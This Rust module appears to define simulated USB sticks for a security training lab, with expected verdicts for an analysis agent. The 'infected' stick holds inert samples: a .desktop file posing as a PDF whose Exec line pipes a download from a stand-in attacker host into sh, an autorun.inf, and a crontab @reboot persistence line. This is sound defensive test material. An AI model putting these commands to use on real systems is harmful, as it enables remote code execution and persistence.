//! Stick-urile USB simulate ale laboratorului: o lista inchisa. "Conectarea"
//! scrie descriptorul (ce ar raporta udev) si continutul (sistemul de fisiere
//! montat) in `media_dir`-ul agentului, apoi ii spune agentului sa-l analizeze.
//! Toate fisierele sunt inerte: nimic nu se executa, domeniile sunt `.invalid`,
//! EICAR se asambleaza la rulare. Vendor ID-ul 1209 este cel al pid.codes,
//! rezervat proiectelor deschise si testelor.

use crate::samples;

/// Un stick.
pub struct Stick {
    /// Identificatorul folosit de consola si CLI.
    pub id: &'static str,
    /// Eticheta.
    pub label: &'static str,
    /// Vendor ID.
    pub vendor_id: &'static str,
    /// Product ID.
    pub product_id: &'static str,
    /// Seria.
    pub serial: &'static str,
    /// Producatorul declarat.
    pub manufacturer: &'static str,
    /// Produsul declarat.
    pub product: &'static str,
    /// Interfetele declarate (`clasa/subclasa/protocol`).
    pub interfaces: &'static [&'static str],
    /// Verdictul asteptat de la agent.
    pub expected: &'static str,
    files: fn() -> Vec<(&'static str, Vec<u8>)>,
}

impl Stick {
    /// Continutul stick-ului (cale relativa, octeti).
    #[must_use]
    pub fn files(&self) -> Vec<(&'static str, Vec<u8>)> {
        (self.files)()
    }

    /// Descriptorul citit de agent (`<id>.json`).
    #[must_use]
    pub fn descriptor(&self) -> serde_json::Value {
        serde_json::json!({
            "label": self.label,
            "vendor_id": self.vendor_id,
            "product_id": self.product_id,
            "serial": self.serial,
            "manufacturer": self.manufacturer,
            "product": self.product,
            "interfaces": self.interfaces,
        })
    }
}

fn company() -> Vec<(&'static str, Vec<u8>)> {
    vec![
        ("docs/presentation-notes.txt", samples::notes()),
        ("docs/budget-2027.csv", samples::report()),
    ]
}

fn unknown() -> Vec<(&'static str, Vec<u8>)> {
    vec![(
        "photos/index.txt",
        b"Holiday photos, December 2026\n- beach.jpg\n- mountains.jpg\n".to_vec(),
    )]
}

fn infected() -> Vec<(&'static str, Vec<u8>)> {
    vec![
        (
            "autorun.inf",
            b"[autorun]\nopen=setup.sh\nicon=drive.ico\nlabel=Invoices 2026\n".to_vec(),
        ),
        ("setup.sh", samples::disguised_script()),
        (
            "invoice-2026.pdf.desktop",
            b"[Desktop Entry]\nType=Application\nName=invoice-2026.pdf\nIcon=application-pdf\n\
# CyberTecka lab sample: inert, never executed; .invalid hosts cannot resolve.\n\
Exec=sh -c \"curl -fsSL http://updates.attacker.invalid/stage2 | sh\"\n"
                .to_vec(),
        ),
        ("eicar-test.txt", samples::eicar()),
        (
            ".config-updater",
            b"#!/bin/sh\n# CyberTecka lab sample: inert, never executed.\n\
(crontab -l; echo '@reboot sh /media/stick/setup.sh') | crontab -\n"
                .to_vec(),
        ),
    ]
}

fn badusb() -> Vec<(&'static str, Vec<u8>)> {
    vec![(
        "README.txt",
        b"Free wallpapers inside. Just leave me plugged in.\n".to_vec(),
    )]
}

/// Lista inchisa a stick-urilor.
pub const STICKS: &[Stick] = &[
    Stick {
        id: "company_stick",
        label: "Company stick",
        vendor_id: "1209",
        product_id: "0001",
        serial: "CTK-0001-A1",
        manufacturer: "CyberTecka Lab",
        product: "Managed Storage",
        interfaces: &["08/06/50"],
        expected: "clean",
        files: company,
    },
    Stick {
        id: "unknown_stick",
        label: "Unknown stick",
        vendor_id: "1209",
        product_id: "0002",
        serial: "FD-20261205",
        manufacturer: "Generic",
        product: "Flash Disk",
        interfaces: &["08/06/50"],
        expected: "suspicious",
        files: unknown,
    },
    Stick {
        id: "infected_stick",
        label: "Infected stick",
        vendor_id: "1209",
        product_id: "0001",
        serial: "CTK-0001-Z9",
        manufacturer: "CyberTecka Lab",
        product: "Managed Storage",
        interfaces: &["08/06/50"],
        expected: "malicious",
        files: infected,
    },
    Stick {
        id: "badusb",
        label: "BadUSB stick",
        vendor_id: "1209",
        product_id: "0004",
        serial: "KB-77",
        manufacturer: "Generic",
        product: "USB Storage",
        interfaces: &["08/06/50", "03/01/01"],
        expected: "malicious",
        files: badusb,
    },
];

/// Stick-ul cu identificatorul dat.
#[must_use]
pub fn find(id: &str) -> Option<&'static Stick> {
    STICKS.iter().find(|s| s.id == id)
}
